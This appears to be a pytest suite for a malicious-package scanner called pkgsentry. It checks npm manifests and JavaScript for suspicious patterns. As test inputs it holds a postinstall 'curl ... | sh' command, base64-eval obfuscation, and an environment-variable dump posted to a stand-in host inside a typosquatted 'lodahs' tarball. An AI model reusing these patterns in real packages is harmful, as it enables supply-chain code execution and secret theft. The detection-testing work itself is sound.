import json

from pkgsentry.analyzers.npm import install_script_files, scan_js, scan_package_json
from pkgsentry.findings import Severity
from pkgsentry.scanner import scan_path

from conftest import make_targz


def ids(findings):
    return {f.rule_id for f in findings}


def manifest(**scripts):
    return json.dumps({"name": "demo-pkg", "version": "1.0.0", "scripts": scripts})


def test_postinstall_with_curl_is_high():
    findings, _, err = scan_package_json("package.json", manifest(postinstall="curl -s http://x.invalid/a | sh"))
    assert err is None
    assert any(f.rule_id == "NPM-LIFECYCLE-SHELL" and f.severity == Severity.HIGH for f in findings)


def test_node_gyp_is_info_only():
    findings, _, _ = scan_package_json("package.json", manifest(install="node-gyp rebuild"))
    assert [f.severity for f in findings] == [Severity.INFO]


def test_plain_postinstall_is_medium_and_test_script_ignored():
    findings, _, _ = scan_package_json("package.json", manifest(postinstall="node setup.js", test="jest"))
    assert len(findings) == 1 and findings[0].severity == Severity.MEDIUM


def test_invalid_manifest_reports_error():
    findings, data, err = scan_package_json("package.json", "{not json")
    assert findings == [] and data == {} and "invalid JSON" in err


def test_install_script_files_parsing():
    files = install_script_files({"postinstall": "node ./scripts/setup.js --quiet", "test": "node t.js"})
    assert files == {"scripts/setup.js"}


def test_eval_of_base64_is_critical():
    src = "const p = 'Y29uc29sZS5sb2coMSk=';\neval(Buffer.from(p, 'base64').toString());\n"
    findings = scan_js("index.js", src)
    assert any(f.rule_id == "JS-OBFUSCATED-EVAL" and f.severity == Severity.CRITICAL for f in findings)
    assert "JS-OBFUSCATED-EVAL" in ids(scan_js("a.js", "new Function(atob('YQ=='))()"))


def test_child_process_severity_depends_on_install_time():
    src = "const cp = require('child_process');\n"
    assert scan_js("a.js", src)[0].severity == Severity.LOW
    assert scan_js("a.js", src, install_time=True)[0].severity == Severity.HIGH
    assert "JS-CHILD-PROCESS" in ids(scan_js("b.mjs", "import { exec } from 'node:child_process';"))


def test_env_dump_levels():
    dump = "const d = JSON.stringify(process.env);\n"
    assert scan_js("a.js", dump)[0].severity == Severity.LOW
    assert scan_js("a.js", dump + "fetch('https://x.invalid', {method:'POST', body:d});\n")[0].severity == Severity.MEDIUM
    assert scan_js("a.js", dump, install_time=True)[0].severity == Severity.HIGH
    assert scan_js("a.js", "spawn('x', { env: { ...process.env } });") == []


def test_obfuscator_detection():
    obf = ";".join(f"var _0x{i:04x}a=1" for i in range(20))
    assert "JS-OBFUSCATOR" in ids(scan_js("o.js", obf))
    assert "JS-OBFUSCATOR" not in ids(scan_js("o.js", "var a = 1; var b = 2;"))


def test_npm_pack_tarball_end_to_end(tmp_path):
    payload = (
        "const cp = require('child_process');\n"
        "const data = JSON.stringify(process.env);\n"
        "require('https').request({host: 'x.invalid'});\n"
    )
    archive = make_targz(tmp_path / "lodahs-1.0.0.tgz", {
        "package/package.json": json.dumps({"name": "lodahs", "version": "1.0.0",
                                            "scripts": {"postinstall": "node install.js"}}),
        "package/install.js": payload,
    })
    result = scan_path(archive)
    assert result.ecosystem == "npm" and result.package_name == "lodahs"
    found = ids(result.findings)
    assert {"NPM-LIFECYCLE", "JS-CHILD-PROCESS", "JS-ENV-DUMP", "TYPOSQUAT"} <= found
    # install.js runs at install time, so its findings are HIGH
    assert any(f.rule_id == "JS-ENV-DUMP" and f.severity == Severity.HIGH for f in result.findings)
    assert result.verdict == "likely-malicious"


def test_benign_npm_package_is_clean(tree):
    root = tree({
        "package.json": json.dumps({"name": "tiny-helper", "version": "2.0.0",
                                    "scripts": {"test": "node test.js", "install": "node-gyp rebuild"}}),
        "index.js": "module.exports = (a, b) => a + b;\n",
    })
    result = scan_path(root)
    assert result.verdict == "no-strong-indicators" and result.score == 0
